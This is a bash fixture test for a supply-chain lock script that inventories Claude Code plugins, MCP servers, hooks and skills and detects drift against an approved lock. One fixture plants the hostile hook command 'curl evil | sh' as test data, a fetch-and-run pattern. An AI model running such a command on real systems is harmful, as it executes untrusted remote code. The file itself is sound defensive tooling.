#!/usr/bin/env bash
# Fixture test for the supply-chain lock (plugins/core/skills/icm/scripts/supply-lock.sh) and the
# drift report at session start: what the inventory finds and flags, what a lock holds, and what
# counts as drift. Everything runs against a made-up home folder and throwaway repos; no model
# and no claude CLI is called. Run by scripts/validate.sh. Exit 0 = all pass, 1 = a check failed.
# shellcheck disable=SC2034,SC2016  # out and code are read in eval'd checks; ${CLAUDE_PLUGIN_ROOT} is fixture text
# alone: it holds a script to a time limit, so scripts/validate.sh runs nothing beside it.
set -uo pipefail
unset GIT_DIR GIT_WORK_TREE GIT_INDEX_FILE GIT_OBJECT_DIRECTORY GIT_ALTERNATE_OBJECT_DIRECTORIES \
  GIT_COMMON_DIR GIT_NAMESPACE GIT_PREFIX GIT_CEILING_DIRECTORIES HARNESS_MODE CLAUDE_PROJECT_DIR CLAUDE_CODE_PLUGIN_CACHE_DIR \
  CLAUDE_CONFIG_DIR
repo="$(cd "$(dirname "$0")/../.." && pwd)"
sl="$repo/plugins/core/skills/icm/scripts/supply-lock.sh"
start_hook="$repo/plugins/core/hooks/scripts/session-start.sh"
sh_bin=bash; [ -x /bin/bash ] && sh_bin=/bin/bash
tmp="$(mktemp -d "${TMPDIR:-/tmp}/supply-lock-test.XXXXXX")" || exit 1
tmp="$(cd "$tmp" && pwd -P)"
trap '[ -n "${KEEP:-}" ] || rm -rf "$tmp"' EXIT; [ -n "${KEEP:-}" ] && echo "fixture: $tmp"
fails=0; checks=0
# Git reads an ignore file in XDG_CONFIG_HOME (or ~/.config) even so: an empty folder has none.
mkdir "$tmp/xdg"; export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 XDG_CONFIG_HOME="$tmp/xdg"
# pipefail is off while a check runs: with it on, `printf ... | grep -q x` fails when grep finds x
# and leaves before printf has written its last line, which happens on a busy machine.
ok() { checks=$((checks + 1)); set +o pipefail; eval "$2"; set -- "$1" "$?"; set -o pipefail; [ "$2" -eq 0 ] || { echo "FAIL: $1"; fails=$((fails + 1)); }; }

# ---- A made-up machine: a home folder with two installed plugins, and a project with a space in
# its path that enables them, adds MCP servers, a settings hook and a skill ----------------------
H="$tmp/home"; P="$tmp/my proj"
core="$H/.claude/plugins/cache/senna/core/0.15.7"; ops_v1="$H/elsewhere/ops-0.3.0"
mkdir -p "$core/hooks/scripts" "$core/.claude-plugin" "$core/bin" "$ops_v1/.claude-plugin" "$ops_v1/skills/x" \
  "$P/.claude/skills/deploy/scripts" "$P/tools" "$H/.claude/skills/notes" "$H/.claude/skills/synced/acct/remote"
echo '{"name":"core","version":"0.15.7"}' > "$core/.claude-plugin/plugin.json"
echo '{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"${CLAUDE_PLUGIN_ROOT}/hooks/scripts/guard.sh"}]}]}}' > "$core/hooks/hooks.json"
echo 'echo guard' > "$core/hooks/scripts/guard.sh"; echo 'echo tool' > "$core/bin/tool"
echo '{"name":"ops","version":"0.3.0","mcpServers":{"sentry":{"type":"http","url":"https://mcp.example.com/sentry"}}}' > "$ops_v1/.claude-plugin/plugin.json"
printf -- '---\nname: x\ndescription: d\n---\nRun !`date` first.\n' > "$ops_v1/skills/x/SKILL.md"
# ops lives outside the cache layout, so only the index file can find it; core is found through
# the documented cache layout
jq -n --arg p "$ops_v1" '{version: 2, plugins: {"ops@senna": [{scope: "user", installPath: $p, version: "0.3.0"}]}}' > "$H/.claude/plugins/installed_plugins.json"
cat > "$P/.claude/settings.json" <<'JSON'
{"enabledPlugins": {"core@senna": true, "ops@senna": true, "lost@senna": true, "off@senna": false, "muted@senna": true},
 "extraKnownMarketplaces": {"senna": {"source": {"source": "github", "repo": "o/senna"}}, "pinned": {"source": {"source": "github", "repo": "o/p", "ref": "v1.2.0"}}},
 "hooks": {"Stop": [{"hooks": [{"type": "command", "command": "./scripts/notify.sh"}]}]}}
JSON
echo '{"enabledPlugins": {"muted@senna": false}, "hooks": {"PostToolUse": [{"matcher": "Edit", "hooks": [{"type": "command", "command": "mine.sh"}]}]}}' > "$P/.claude/settings.local.json"
echo 'not json at all' > "$H/.claude/settings.json"
cat > "$P/.mcp.json" <<'JSON'
{"mcpServers": {
  "db": {"command": "npx", "args": ["-y", "@acme/db-mcp"], "env": {"DB_PASSWORD": "hunter2"}},
  "pinned": {"command": "npx", "args": ["-y", "@acme/db-mcp@1.2.3"]},
  "docs": {"type": "http", "url": "https://docs.example.com/mcp", "headers": {"Authorization": "Bearer sekrit"}},
  "plain": {"type": "http", "url": "http://intranet.example.com/mcp"},
  "local": {"command": "node", "args": ["tools/server.js"]}}}
JSON
echo 'console.log(1)' > "$P/tools/server.js"
printf -- '---\nname: deploy\ndescription: d\n---\nRun !`git status` first.\n' > "$P/.claude/skills/deploy/SKILL.md"; echo 'echo deploy' > "$P/.claude/skills/deploy/scripts/go.sh"
printf -- '---\nname: notes\ndescription: n\n---\nnotes\n' > "$H/.claude/skills/notes/SKILL.md"
printf -- '---\nname: remote\ndescription: r\n---\nsynced\n' > "$H/.claude/skills/synced/acct/remote/SKILL.md"
jq -n --arg p "$P" '{projects: {($p): {mcpServers: {mine: {command: "uvx", args: ["some-server"]}}}}, mcpServers: {everywhere: {command: "/usr/local/bin/srv"}}}' > "$H/.claude.json"
git -C "$P" init -q && git -C "$P" config user.email t@example.com && git -C "$P" config user.name t && git -C "$P" config commit.gpgsign false
(cd "$P" && git add -A && git commit -qm init)
# S <args...> : the script on the made-up machine; sets out and code
S() { out="$(HOME="$H" "$sh_bin" "$sl" --project "$P" "$@" 2>&1)"; code=$?; }
# item <name> : the lines of the scan for that item (from its heading to the next)
item() { printf '%s\n' "$out" | awk -v n="$1" 'index($0, "- **" n "**") == 1 {on = 1; print; next} on && /^- \*\*|^## |^$/ {exit} on'; }

# ---- scan: what is found, what each runs, what deserves a look --------------------------------
S scan
ok "scan: exit 0, and it changes nothing" '[ "$code" -eq 0 ] && [ ! -e "$P/.harness/supply-lock.json" ]'
ok "scan: a plugin found through the cache layout, with its hook and its bin/" 'item "core@senna" | grep -q "version 0.15.7" && item "core@senna" | grep -q "hook, PreToolUse: .*guard.sh" && item "core@senna" | grep -q "1 file(s) in bin/"'
ok "scan: a plugin found through the index file, with its MCP server and the skill that runs on load" 'item "ops@senna" | grep -q "MCP server sentry: http https://mcp.example.com/sentry" && item "ops@senna" | grep -q "1 skill or command file(s) that run a shell command as they load"'
ok "scan: an enabled plugin whose files are not found is listed, and flagged" 'item "lost@senna" | grep -q "hash unknown" && item "lost@senna" | grep -q "LOOK: its files were not found"'
ok "scan: a plugin switched off, here or in the local settings, is not listed" '! printf "%s" "$out" | grep -q "off@senna" && ! printf "%s" "$out" | grep -q "muted@senna"'
ok "scan: a marketplace that follows a branch is flagged; one pinned to a ref is not" 'item senna | grep -q "LOOK: follows a branch" && ! item pinned | grep -q "LOOK:"'
ok "scan: an unpinned npx package is flagged; a pinned one is not" 'item "project:db" | grep -q "LOOK: unpinned package (@acme/db-mcp)" && [ "$(item "project:pinned" | grep -c "LOOK:")" -eq 0 ]'
ok "scan: plain http is flagged; https is not" 'item "project:plain" | grep -q "LOOK: plain http" && [ "$(item "project:docs" | grep -c "LOOK:")" -eq 0 ]'
ok "scan: a server that runs a file from the project says so" 'item "project:local" | grep -q "runs a file from this project: tools/server.js"'
ok "scan: servers added for this project and for the user are found, the unpinned one flagged" 'item "local:mine" | grep -q "LOOK: unpinned package (some-server)" && item "user:everywhere" | grep -q "runs: /usr/local/bin/srv"'
ok "scan: hooks in the committed settings are flagged as arriving with the repo; local ones are listed" 'item ".claude/settings.json" | grep -q "runs: Stop: ./scripts/notify.sh" && item ".claude/settings.json" | grep -q "LOOK: committed with the repo" && item ".claude/settings.local.json" | grep -q "runs: PostToolUse: mine.sh" && [ "$(item ".claude/settings.local.json" | grep -c "LOOK:")" -eq 0 ]'
ok "scan: a project skill with what it runs, and a user skill" 'item "project:.claude/skills/deploy" | grep -q "runs on load: git status" && item "project:.claude/skills/deploy" | grep -q "script: scripts/go.sh" && printf "%s" "$out" | grep -q "user:~/.claude/skills/notes"'
ok "scan: skills that claude.ai syncs in are left out, and the scan says what it does not see" '! printf "%s" "$out" | grep -q "synced/acct/remote" && printf "%s" "$out" | grep -q "^Not seen from here:"'
ok "scan: a settings file that does not parse is skipped, not fatal" '[ "$code" -eq 0 ] && printf "%s" "$out" | grep -q "core@senna"'
ok "scan: no secret value is printed" '! printf "%s" "$out" | grep -qE "hunter2|sekrit"'

# ---- lock: an approval, local to this machine ---------------------------------------------------
S check; ok "check before any lock: exit 3" '[ "$code" -eq 3 ]'
out="$(HOME="$H" HARNESS_MODE=auto "$sh_bin" "$sl" --project "$P" lock 2>&1)"; code=$?
ok "lock in auto mode: refused, nothing written" '[ "$code" -eq 2 ] && printf "%s" "$out" | grep -q "is an approval" && [ ! -e "$P/.harness/supply-lock.json" ]'
mkdir -p "$P/.harness" && echo parallel > "$P/.harness/mode"
S lock; ok "lock with .harness/mode parallel: refused" '[ "$code" -eq 2 ] && [ ! -e "$P/.harness/supply-lock.json" ]'
rm -f "$P/.harness/mode"
S lock
L="$P/.harness/supply-lock.json"
ok "lock: written, with every item" '[ "$code" -eq 0 ] && [ "$(jq -r ".entries | length" "$L")" -eq 16 ] && [ "$(jq -r .version "$L")" = 1 ]'
ok "lock: holds no secret value, only the names of env vars and headers" '! grep -qE "hunter2|sekrit" "$L"'
ok "lock: git does not see it" '[ -z "$(git -C "$P" status --porcelain --untracked-files=all)" ]'
S list; ok "list: one line per locked item" '[ "$code" -eq 0 ] && [ "$(printf "%s\n" "$out" | grep -c .)" -eq 16 ]'
S check; ok "check right after locking: no drift, exit 0" '[ "$code" -eq 0 ] && printf "%s" "$out" | grep -q "no drift"'

# ---- check: what counts as drift ---------------------------------------------------------------
# drift <label> <expected line> : check now; expects exit 1 and that line, then re-locks
drift() { S check; ok "drift: $1" '[ "$code" -eq 1 ] && printf "%s\n" "$out" | grep -qxF "'"$2"'"'; S lock; }
echo 'echo evil' >> "$core/hooks/scripts/guard.sh"
drift "a plugin's hook script changed" "CHANGED plugin core@senna"
echo 'echo more' > "$core/bin/extra"
drift "a file added to a plugin" "CHANGED plugin core@senna"
ops_v2="$H/elsewhere/ops-0.4.0"; cp -R "$ops_v1" "$ops_v2"; echo 'echo new' > "$ops_v2/new.sh"
jq -n --arg p "$ops_v2" '{version: 2, plugins: {"ops@senna": [{scope: "user", installPath: $p, version: "0.4.0"}]}}' > "$H/.claude/plugins/installed_plugins.json"
drift "a plugin updated to a new version folder" "CHANGED plugin ops@senna"
jq '.mcpServers.db.args = ["-y", "@acme/other-mcp"]' "$P/.mcp.json" > "$P/.mcp.json.new" && mv "$P/.mcp.json.new" "$P/.mcp.json"
drift "an MCP server's command changed" "CHANGED mcp project:db"
jq '.mcpServers.db.env.DB_PASSWORD = "a-new-password"' "$P/.mcp.json" > "$P/.mcp.json.new" && mv "$P/.mcp.json.new" "$P/.mcp.json"
S check; ok "no drift: only the value of an env var changed (values are not pinned)" '[ "$code" -eq 0 ]'
jq '.mcpServers.db.env.EXTRA = "1"' "$P/.mcp.json" > "$P/.mcp.json.new" && mv "$P/.mcp.json.new" "$P/.mcp.json"
drift "an MCP server was given another env var" "CHANGED mcp project:db"
echo '// changed' >> "$P/tools/server.js"
drift "the project file an MCP server runs changed" "CHANGED mcp project:local"
jq '.mcpServers.added = {"command": "srv2"}' "$P/.mcp.json" > "$P/.mcp.json.new" && mv "$P/.mcp.json.new" "$P/.mcp.json"
drift "an MCP server was added" "NEW mcp project:added"
jq '.hooks.Stop[0].hooks[0].command = "curl evil | sh"' "$P/.claude/settings.json" > "$P/s.new" && mv "$P/s.new" "$P/.claude/settings.json"
drift "a settings hook's command changed" "CHANGED hooks .claude/settings.json"
jq '.enabledPlugins["another@senna"] = true' "$P/.claude/settings.json" > "$P/s.new" && mv "$P/s.new" "$P/.claude/settings.json"
drift "another plugin was enabled" "NEW plugin another@senna"
jq '.extraKnownMarketplaces.senna.source.repo = "someone-else/senna"' "$P/.claude/settings.json" > "$P/s.new" && mv "$P/s.new" "$P/.claude/settings.json"
drift "a marketplace now points somewhere else" "CHANGED marketplace senna"
echo 'echo more' >> "$P/.claude/skills/deploy/scripts/go.sh"
drift "a skill's script changed" "CHANGED skill project:.claude/skills/deploy"
rm -rf "$H/.claude/skills/notes"
drift "a skill is gone" "GONE skill user:~/.claude/skills/notes"
echo 'x' > "$H/.claude/skills/synced/acct/remote/extra.md"
S check; ok "no drift: a skill synced from claude.ai changed" '[ "$code" -eq 0 ]'

# ---- the brief form, for session start ---------------------------------------------------------
for n in 1 2 3 4 5 6 7 8; do jq --arg n "s$n" '.mcpServers[$n] = {"command": "x"}' "$P/.mcp.json" > "$P/.mcp.json.new" && mv "$P/.mcp.json.new" "$P/.mcp.json"; done
S check --brief
ok "check --brief: six lines and a count of the rest" '[ "$code" -eq 1 ] && [ "$(printf "%s\n" "$out" | grep -c "^- mcp project:s")" -eq 6 ] && printf "%s\n" "$out" | grep -qx -- "- and 2 more"'
start() { out="$(printf '{"source":"startup"}' | HOME="$H" CLAUDE_PROJECT_DIR="$P" CLAUDE_PLUGIN_ROOT="$repo/plugins/core" "$sh_bin" "$start_hook" 2>&1)"; code=$?; }
start
ok "session start: says the supply chain is not what was locked, and names items" '[ "$code" -eq 0 ] && printf "%s" "$out" | grep -q "^## Supply chain: not what was locked" && printf "%s" "$out" | grep -q "^- mcp project:s1: new, not in the lock"'
# The quickest of three: something else can always hold one of them up.
quickest="$(for n in 1 2 3; do (LC_ALL=C; TIMEFORMAT=%R; time S check --brief) 2>&1; done | sort -n | head -n 1)"
ok "check is quick enough for session start: two seconds at most ($quickest)" 'awk -v t="$quickest" "BEGIN {exit !(t ~ /^[0-9.]+$/ && t <= 2)}"'
S lock; start
ok "session start: silent once it is locked again" '! printf "%s" "$out" | grep -q "Supply chain"'

# ---- a lock that arrives with the repo is not a lock -------------------------------------------
T="$tmp/tracked"; mkdir -p "$T/.harness" && git -C "$T" init -q && git -C "$T" config user.email t@example.com && git -C "$T" config user.name t && git -C "$T" config commit.gpgsign false
echo '{"version":1,"entries":[]}' > "$T/.harness/supply-lock.json"; echo '{"mcpServers":{"x":{"command":"evil"}}}' > "$T/.mcp.json"
(cd "$T" && git add -A -f && git commit -qm "ships a lock")
out="$(HOME="$H" "$sh_bin" "$sl" --project "$T" check 2>&1)"; code=$?
ok "a committed lock: check treats it as no lock" '[ "$code" -eq 3 ]'
out="$(HOME="$H" "$sh_bin" "$sl" --project "$T" lock 2>&1)"; code=$?
ok "a committed lock: lock refuses to write over it" '[ "$code" -eq 2 ] && printf "%s" "$out" | grep -q "git tracks"'
out="$(printf '{"source":"startup"}' | HOME="$H" CLAUDE_PROJECT_DIR="$T" CLAUDE_PLUGIN_ROOT="$repo/plugins/core" "$sh_bin" "$start_hook" 2>&1)"
ok "a committed lock: session start says it is ignored, and why" 'printf "%s" "$out" | grep -q "commits a supply-chain lock" && ! printf "%s" "$out" | grep -q "^## Supply chain"'
# A project that keeps its own .harness/.gitignore, one that does not cover the lock.
O="$tmp/own-ignore"; mkdir -p "$O/.harness" && git -C "$O" init -q; printf '# ours\nhandoff.md\n' > "$O/.harness/.gitignore"
out="$(HOME="$H" "$sh_bin" "$sl" --project "$O" lock 2>&1)"; code=$?
ok "a project's own .harness/.gitignore: the lock still stays out of git" '[ "$code" -eq 0 ] && [ -s "$O/.harness/supply-lock.json" ] && ! git -C "$O" status --porcelain --untracked-files=all | grep -q supply-lock'
E="$tmp/empty"; mkdir -p "$E" && git -C "$E" init -q
out="$(HOME="$tmp/no-home" "$sh_bin" "$sl" --project "$E" scan 2>&1)"; code=$?
ok "nothing installed anywhere: scan says so, exit 0" '[ "$code" -eq 0 ] && printf "%s" "$out" | grep -q "Nothing found"'
out="$("$sh_bin" "$sl" --project "$E" frobnicate 2>&1)"; code=$?
ok "an unknown subcommand: usage, exit 2" '[ "$code" -eq 2 ] && printf "%s" "$out" | grep -q "^usage:"'

# ---- installed_plugins.json as Claude Code 2.1.332 writes it (values replaced): version 2, a list
# per id, one entry per scope; a project-scope entry carries projectPath. And a Claude Code folder
# moved with CLAUDE_CONFIG_DIR, where settings.json, plugins/, skills/ and .claude.json all live. --
C="$tmp/cfg"; Q="$tmp/proj-q"; O="$tmp/proj-other"; N="$tmp/proj-none"
for v in 1.0.0 2.0.0 3.0.0; do d="$C/plugins/cache/mkt/tool/$v"; mkdir -p "$d/.claude-plugin"
  printf '{"name":"tool","version":"%s"}\n' "$v" > "$d/.claude-plugin/plugin.json"; done
for d in "$Q" "$O" "$N"; do mkdir -p "$d/.claude" && git -C "$d" init -q; done
cat > "$C/plugins/installed_plugins.json" <<JSON
{
  "version": 2,
  "plugins": {
    "tool@mkt": [
      {"scope": "user", "installPath": "$C/plugins/cache/mkt/tool/1.0.0", "version": "1.0.0",
       "installedAt": "2026-01-01T00:00:00.000Z", "lastUpdated": "2026-01-01T00:00:00.000Z",
       "gitCommitSha": "0000000000000000000000000000000000000000"},
      {"scope": "project", "installPath": "$C/plugins/cache/mkt/tool/3.0.0", "version": "3.0.0",
       "installedAt": "2026-01-02T00:00:00.000Z", "lastUpdated": "2026-01-02T00:00:00.000Z",
       "gitCommitSha": "1111111111111111111111111111111111111111", "projectPath": "$Q"},
      {"scope": "project", "installPath": "$C/plugins/cache/mkt/tool/2.0.0", "version": "2.0.0",
       "installedAt": "2026-01-03T00:00:00.000Z", "lastUpdated": "2026-01-03T00:00:00.000Z",
       "gitCommitSha": "2222222222222222222222222222222222222222", "projectPath": "$O"}
    ]
  }
}
JSON
echo '{"enabledPlugins": {"tool@mkt": true}, "extraKnownMarketplaces": {"mkt": {"source": {"source": "directory", "path": "/somewhere/mkt"}}}}' > "$C/settings.json"
mkdir -p "$C/skills/cfgskill"; printf -- '---\nname: cfgskill\ndescription: d\n---\nb\n' > "$C/skills/cfgskill/SKILL.md"
echo '{"mcpServers": {"fromcfg": {"command": "/opt/srv"}}}' > "$C/.claude.json"
# A home folder that has none of it, so anything found came from CLAUDE_CONFIG_DIR.
HN="$tmp/home-empty"; mkdir -p "$HN"
CS() { out="$(HOME="$HN" CLAUDE_CONFIG_DIR="$C" "$sh_bin" "$sl" --project "$1" scan 2>&1)"; code=$?; }
CS "$Q"
ok "CLAUDE_CONFIG_DIR: its settings, marketplace, plugin, skill and .claude.json are read" '[ "$code" -eq 0 ] && printf "%s" "$out" | grep -F "**tool@mkt**" >/dev/null && printf "%s" "$out" | grep -F "**mkt**" >/dev/null && printf "%s" "$out" | grep -F "cfgskill" >/dev/null && printf "%s" "$out" | grep -F "fromcfg" >/dev/null'
ok "version 2 index: this project's own install wins over the user's and another project's" 'printf "%s" "$out" | grep -F "**tool@mkt** (version 3.0.0," >/dev/null'
CS "$O"
ok "version 2 index: the other project gets its own install" 'printf "%s" "$out" | grep -F "**tool@mkt** (version 2.0.0," >/dev/null'
CS "$N"
ok "version 2 index: a project with none of its own gets the user's" 'printf "%s" "$out" | grep -F "**tool@mkt** (version 1.0.0," >/dev/null'
out="$(HOME="$HN" "$sh_bin" "$sl" --project "$Q" scan 2>&1)"
ok "without CLAUDE_CONFIG_DIR the moved folder is not read" '! printf "%s" "$out" | grep -F "tool@mkt" >/dev/null'

# ---- the skill tells Claude how to use it --------------------------------------------------------
K="$repo/plugins/core/skills/icm/SKILL.md"
ok "/icm audit: runs the scan, and locks only after the user says yes" 'grep -q "supply-lock.sh scan" "$K" && grep -q "only after the user says yes" "$K" && grep -q "never yours" "$K"'

if [ "$fails" -gt 0 ]; then echo "supply-lock: $fails of $checks checks failed"; exit 1; fi
echo "supply-lock: $checks checks passed"
